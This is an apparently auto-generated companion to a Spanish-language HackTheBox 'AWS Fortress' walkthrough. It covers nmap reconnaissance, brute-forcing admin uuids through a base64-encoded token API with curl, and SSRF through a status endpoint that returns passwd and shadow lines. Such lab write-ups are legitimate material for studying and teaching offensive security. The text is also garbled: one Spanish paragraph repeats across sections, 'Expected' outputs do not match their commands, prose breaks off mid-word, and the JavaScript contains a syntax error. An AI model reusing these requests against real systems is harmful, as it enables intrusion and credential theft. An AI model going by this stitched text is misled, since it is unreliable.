# AWS Fortress HackTheBox

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84755EA000417619`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut1/index2.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut1/index2.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

## Concept

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

## Objective

Reproduce the documented solution for AWS Fortress HackTheBox and recover the flag.

## Prerequisites

- Install: pip install -r requirements.txt; sudo apt install awscli -y

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Escaneo de puertos
- Escaneo de puertos (command 2)
- Escaneo de puertos (command 3)
- Early Access

## Tools

nmap, burpsuite, sqlmap, curl, wget, netcat, python, pwntools, gdb, strings, file, binwalk, john, openssl, ghidra, radare2

## Phases

### recon: Escaneo de puertos

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET
Nmap scan report for {target_ip}
Host is up (0.040s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.52 ((Win64))
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.52 (Win64)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: amzcorp.local0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Doma

### recon: Escaneo de puertos (command 2)

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nmap -sCV -p
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET
Nmap scan report for {target_ip}
Host is up (0.040s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.52 ((Win64))
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.52 (Win64)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: amzcorp.local0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Doma

### recon: Escaneo de puertos (command 3)

Info: Veremos que hay varios puertos abiertos, entre ellos nos llama la atencion el puerto 80, WinRM, Kerberos, entre otros, si accedemos al 80 directamente desde la IP, veremos que nos esta intentando realizar una resolucion DNS al dominio jobs.amzcorp.local, por lo que vamos añadirlo a nuestro archivo hosts. Lo guardamos y si probamos a entrar de nuevo... Info:

```bash
nano /etc/hosts

#Dentro del nano
           jobs.amzcorp.local
```

**Expected:** Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-25 12:47 CET
Nmap scan report for {target_ip}
Host is up (0.040s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.52 ((Win64))
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.52 (Win64)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-12-25 11:48:16Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: amzcorp.local0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Doma

### analysis: Early Access

Veremos un login aparentemente normal, pero podremos registrar una cuenta, una vez que hayamos creado una cuenta en AWS, vamos a iniciar sesion con la misma, hecho esto veremos lo siguiente: Vemos una dashboard normal, pero si inspeccionamos el codigo veremos la siguiente linea: Hay un script bastante interesante en el que si entramos veremos lo siguiente: Vemos que es el unico codigo que esta ofuscado lo cual llama bastante la atencion, vamos a utilizar una pagina llamada de4js. URL = Pagina de

Documented artifact:

**Expected:** "use strict";
const d = document;
d.addEventListener("DOMContentLoaded", function (event) {

    const swalWithBootstrapButtons = Swal.mixin({
        customClass: {
            confirmButton: 'btn btn-primary me-3',
            cancelButton: 'btn btn-gray'
        },
        buttonsStyling: false
    });

    var themeSettingsEl = document.getElementById('theme-settings');
    var themeSettingsExpandEl = document.getElementById('theme-settings-expand');

    if (themeSettingsEl) {

        var themeSettingsCollapse = new bootstrap.Collapse(themeSettingsEl, {
            show: true,
            toggle: false
        });

        if (window.localStorage.getItem('settings_expanded') === 'true') {
            themeSettingsCollapse.show();
            themeSettingsExpandEl.classList.remove('show');
        } else {
            themeSettingsCollapse.hide();
            themeSettingsExpandEl.classList.add('show');
        }

        themeSettingsEl.addEventListener('hidden.bs.collapse', func

### analysis: Early Access (command 2)

Veremos un login aparentemente normal, pero podremos registrar una cuenta, una vez que hayamos creado una cuenta en AWS, vamos a iniciar sesion con la misma, hecho esto veremos lo siguiente: Vemos una dashboard normal, pero si inspeccionamos el codigo veremos la siguiente linea: Hay un script bastante interesante en el que si entramos veremos lo siguiente: Vemos que es el unico codigo que esta ofuscado lo cual llama bastante la atencion, vamos a utilizar una pagina llamada de4js. URL = Pagina de

```js
// FUNCION GENERAR TOKEN

function GenerateToken() {
    var generate_token = document.getElementById('generate_token');
    var api_token = document.getElementById('api_token');
    var output = document.getElementById('output');
    output.innerHTML = '';
    if (username.value == "") {
        output.innerHTML = "Username value cannot be empty!";
        setTimeout(() => {
            document.getElementById('closeAlert');
        }, 2000);
        return;
    }
    xhr.open('POST', '/api/v4/tokens/generate_token');
    xhr.responseType = 'json';
    xhr.onload = function (e) {
        if (this.status == 200) {
            api_token.append(this.response['token']);
        }
    };
    data = {
        "generate_token": generate_token
    }
    xhr.send(data);
}

// FUNCION OBTENER TOKEN

function GetToken() {
    var uuid = document.getElementById('uuid');
    var username = document.getElementById('username');
    var api_token = document.getElementById('api_token');
    var output = document.getElementById('output');
    output.innerHTML = '';
    if (username.value == "") {
        output.innerHTML = "Username value cannot be empty!";
        setTimeout(() => {
            document.getElementById('closeAlert');
        }, 2000);
        return;
    }
    xhr.open('POST', '/api/v4/tokens/get');
    xhr.responseType = 'json';
    xhr.onload = function (e) {
        if (this.status == 200) {
            api_token.append(this.response['token']);
        }
    };
    data = btoa('{"get_token": "True", "uuid":' + uuid ',"username":' + username + '}');
    xhr.send({
        "data": data
    });
}
```

**Expected:** "use strict";
const d = document;
d.addEventListener("DOMContentLoaded", function (event) {

    const swalWithBootstrapButtons = Swal.mixin({
        customClass: {
            confirmButton: 'btn btn-primary me-3',
            cancelButton: 'btn btn-gray'
        },
        buttonsStyling: false
    });

    var themeSettingsEl = document.getElementById('theme-settings');
    var themeSettingsExpandEl = document.getElementById('theme-settings-expand');

    if (themeSettingsEl) {

        var themeSettingsCollapse = new bootstrap.Collapse(themeSettingsEl, {
            show: true,
            toggle: false
        });

        if (window.localStorage.getItem('settings_expanded') === 'true') {
            themeSettingsCollapse.show();
            themeSettingsExpandEl.classList.remove('show');
        } else {
            themeSettingsCollapse.hide();
            themeSettingsExpandEl.classList.add('show');
        }

        themeSettingsEl.addEventListener('hidden.bs.collapse', func

### exploitation: Bruteforce "uuid" (admin)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag)

```bash
echo '{"get_token": "True", "uuid": "1", "username": "admin"}' | base64
```

**Expected:** [+] uuid: 955
{
  "flag": "<REDACTED_FLAG>",
  "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a",
  "username": "admin",
  "uuid": "955"
}

### exploitation: Bruteforce "uuid" (admin) (command 2)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag)

Documented artifact:
eyJnZXRfdG9rZW4iOiAiVHJ1ZSIsICJ1dWlkIjogIjEiLCAidXNlcm5hbWUiOiAiYWRtaW4ifQ==

**Expected:** [+] uuid: 955
{
  "flag": "<REDACTED_FLAG>",
  "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a",
  "username": "admin",
  "uuid": "955"
}

### exploitation: Bruteforce "uuid" (admin) (command 3)

Vamos a probar que nos da si enviamos uno de forma erronea para montar nuestro script de forma correcta. Info: Ahora esto que esta codificado en Base64 se lo pasamos como Data ya que es como observamos en la funcion. Info: Sabiendo esto vamos a crear el siguiente script: bruteUUID.py Ahora vamos a ejecutarlo de esta forma: Info: Despues de un rato veremos que ha funcionado el admin es el uuid numero 955 y con ello nos muestra toda la informacion incuyendo la primera flag. Early Access (Flag)

```bash
curl -s -X POST "http://jobs.amzcorp.local/api/v4/tokens/get" -H "Content-Type: application/json" -H "Cookie: session=" -d '{"data":"eyJnZXRfdG9rZW4iOiAiVHJ1ZSIsICJ1dWlkIjogIjEiLCAidXNlcm5hbWUiOiAiYWRtaW4ifQ=="}'
```

**Expected:** [+] uuid: 955
{
  "flag": "<REDACTED_FLAG>",
  "token": "98d7f87065c5242ef5d3f6973720293ec58e434281e8195bef26354a6f0e931a1fd50a72ebfc8ead820cb38daca218d771d381259fd5d1a050b6620d1066022a",
  "username": "admin",
  "uuid": "955"
}

### analysis: Inspector

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa

```bash
curl -s "http://jobs.amzcorp.local/api/v4/status" | jq
```

### analysis: Inspector (command 2)

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa

Documented artifact:
{
  "site_status": [
    {
      "site": "amzcorp.local",
      "status": "OK"
    },
    {
      "site": "jobs.amzcorp.local",
      "status": "OK"
    },
    {
      "site": "services.amzcorp.local",
      "status": "OK"
    },
    {
      "site": "cloud.amzcorp.local",
      "status": "OK"
    },
    {
      "site": "inventory.amzcorp.local",
      "status": "OK"
    },
    {
      "site": "workflow.amzcorp.local",
      "status": "OK"
    },
    {
      "site": "company-support.amzcorp.local",
      "status": "OK"
    }
  ]
}

### analysis: Inspector (command 3)

Con ese TOKEN que obtuvimos no podemos intercambiarlo por la sesion que tenemos actualmente ya que no funciona de esa forma, por lo que tendremos que ver otra forma en la que poder utilizarlo. Si observamos el estado de los subdominios veremos varios interesantes. Info: Nos revela varios subdominios los cuales vamos añadir en nuestro archivo hosts. Lo guardamos y si probamos a ir a cada una de ellas, veremos lo siguiente: cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local Esas pa

```bash
nano /etc/hosts

#Dentro del nano
             jobs.amzcorp.local amzcorp.local services.amzcorp.local cloud.amzcorp.local inventory.amzcorp.local workflow.amzcorp.local company-support.amzcorp.local
```

### analysis: SSRF mediante API "status"

Despues de un rato haciendo pruebas, vemos lo siguiente: Info: Vemos que con esa construccion de peticion nos pone que requiere de un TOKEN, por lo que vamos a utilizar el de admin de esta forma: Visualizaremos excesiba informacion, esto quiere decir que esta funcionando, pero es inviable visualizar tanta informacion de esta forma, por lo que vamos a filtrarla: Hecho esto si leemos dicho archivo veremos tambien mucha informacion, pero en este caso mas filtrada y de mejor forma. Despues de una la

```bash
curl -X POST "http://jobs.amzcorp.local/api/v4/status" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://logs.amzcorp.local"}' | jq
```

**Expected:** # Unlike any other crontab you don't have to run the `crontab'
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
list:*:18906:0:99999:7:::

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut1/index2.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut1/index2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
